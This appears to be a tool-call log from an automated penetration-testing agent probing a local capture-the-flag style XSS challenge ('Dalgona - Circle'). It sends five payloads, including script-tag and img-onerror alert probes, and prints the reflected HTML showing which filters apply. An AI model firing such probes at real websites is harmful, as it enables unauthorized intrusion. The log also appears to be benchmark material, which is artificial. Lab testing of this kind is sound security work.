# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N2cdt2QSQ60KRLoymQCRm5PYpl
- **Identifier**: probe_filter_rules

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 10
method: GET
query:
    name: '{{params(p)}}'
redirect-times: 3
runtime_id: b6f7fdf9-5d4e-453f-aeb3-8d47ddb4bf43
save-packet: true
timeout: 10
url: http://127.0.0.1:33066/page
variables:
    p:
        - hello
        - <XSS>
        - '"`''><XSS>'
        - <script>alert('XSS')</script>
        - <img src=x onerror=alert('XSS')>
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 900,
      "duration_ms": 199,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=hello",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=hello HTTP/1.1\r\nHost: 127.0.0.1:33066\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-request-3025434116.txt",
      "request_sent": true,
      "request_size": 185,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 05:31:32 GMT\r\nContent-Length: 900\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"hello\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-response-70106857.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 05:31:32 GMT\r\nContent-Length: 900\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"hello\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1055,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33066/page?name=hello"
    },
    {
      "artifact_error": null,
      "body_size": 900,
      "duration_ms": 203,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%3CXSS%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%3CXSS%3E HTTP/1.1\r\nHost: 127.0.0.1:33066\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-request-2505448525.txt",
      "request_sent": true,
      "request_size": 189,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 05:31:32 GMT\r\nContent-Length: 900\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\u003cXSS\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-response-515715935.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 05:31:32 GMT\r\nContent-Length: 900\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\u003cXSS\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1055,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33066/page?name=%3CXSS%3E"
    },
    {
      "artifact_error": null,
      "body_size": 904,
      "duration_ms": 198,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%22%60%27%3E%3CXSS%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%22%60%27%3E%3CXSS%3E HTTP/1.1\r\nHost: 127.0.0.1:33066\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-request-3734641905.txt",
      "request_sent": true,
      "request_size": 201,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 05:31:33 GMT\r\nContent-Length: 904\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"`'\u003e\u003cXSS\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-response-1999620913.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 05:31:33 GMT\r\nContent-Length: 904\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"`'\u003e\u003cXSS\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1059,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33066/page?name=%22%60%27%3E%3CXSS%3E"
    },
    {
      "artifact_error": null,
      "body_size": 912,
      "duration_ms": 204,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E HTTP/1.1\r\nHost: 127.0.0.1:33066\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-request-918083754.txt",
      "request_sent": true,
      "request_size": 227,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 05:31:33 GMT\r\nContent-Length: 912\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\u003c\u003ealert('XSS')\u003c/\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-response-230201450.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 05:31:33 GMT\r\nContent-Length: 912\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\u003c\u003ealert('XSS')\u003c/\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1067,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33066/page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E"
    },
    {
      "artifact_error": null,
      "body_size": 927,
      "duration_ms": 216,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E HTTP/1.1\r\nHost: 127.0.0.1:33066\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-request-2384376349.txt",
      "request_sent": true,
      "request_size": 228,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 05:31:33 GMT\r\nContent-Length: 927\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\u003cimg src=x onerror=alert('XSS')\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-response-4211287545.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 05:31:33 GMT\r\nContent-Length: 927\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\u003cimg src=x onerror=alert('XSS')\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1082,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33066/page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-results-911594321.txt",
  "request_completed_count": 5,
  "request_count": 5,
  "request_sent_count": 5,
  "response_received_count": 5,
  "status_code_distribution": {
    "200": 5
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 5 requests, concurrent=1 ===
[info] [1/5] http://127.0.0.1:33066/page?name=hello -> status=200, body=900 bytes, duration=199ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/5] http://127.0.0.1:33066/page?name=%3CXSS%3E -> status=200, body=900 bytes, duration=203ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/5] http://127.0.0.1:33066/page?name=%22%60%27%3E%3CXSS%3E -> status=200, body=904 bytes, duration=198ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/5] http://127.0.0.1:33066/page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E -> status=200, body=912 bytes, duration=204ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/5] http://127.0.0.1:33066/page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E -> status=200, body=927 bytes, duration=216ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-results-911594321.txt
[info] === Batch Request Summary ===
Total: 5, Sent: 5, Responses: 5, Filtered: 0, Transport errors: 0
Status distribution: map[200:5]

--- Request #1 ---
URL: http://127.0.0.1:33066/page?name=hello
Path: /page?name=hello
HTTPS: false
Status: 200
Size: 900 bytes
Duration: 199ms
request #1 packet (preview):
GET /page?name=hello HTTP/1.1
Host: 127.0.0.1:33066
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-response-70106857.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 05:31:32 GMT
Content-Length: 900


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="hello">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
URL: http://127.0.0.1:33066/page?name=%3CXSS%3E
Path: /page?name=%3CXSS%3E
HTTPS: false
Status: 200
Size: 900 bytes
Duration: 203ms
request #2 packet (preview):
GET /page?name=%3CXSS%3E HTTP/1.1
Host: 127.0.0.1:33066
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-response-515715935.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 05:31:32 GMT
Content-Length: 900


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<XSS>">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
URL: http://127.0.0.1:33066/page?name=%22%60%27%3E%3CXSS%3E
Path: /page?name=%22%60%27%3E%3CXSS%3E
HTTPS: false
Status: 200
Size: 904 bytes
Duration: 198ms
request #3 packet (preview):
GET /page?name=%22%60%27%3E%3CXSS%3E HTTP/1.1
Host: 127.0.0.1:33066
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-response-1999620913.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 05:31:33 GMT
Content-Length: 904


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""`'><XSS>">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
URL: http://127.0.0.1:33066/page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Path: /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
HTTPS: false
Status: 200
Size: 912 bytes
Duration: 204ms
request #4 packet (preview):
GET /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E HTTP/1.1
Host: 127.0.0.1:33066
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-response-230201450.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 05:31:33 GMT
Content-Length: 912


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<>alert('XSS')</>">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
URL: http://127.0.0.1:33066/page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E
Path: /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E
HTTPS: false
Status: 200
Size: 927 bytes
Duration: 216ms
request #5 packet (preview):
GET /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:33066
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-132648_pid1237175/temp/http-response-4211287545.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 05:31:33 GMT
Content-Length: 927


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<img src=x onerror=alert('XSS')>">
                </form>
            </div>
        </div>
    </html>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page?name=hello | 200 | 900 | 199ms | 
2 | /page?name=%3CXSS%3E | 200 | 900 | 203ms | 
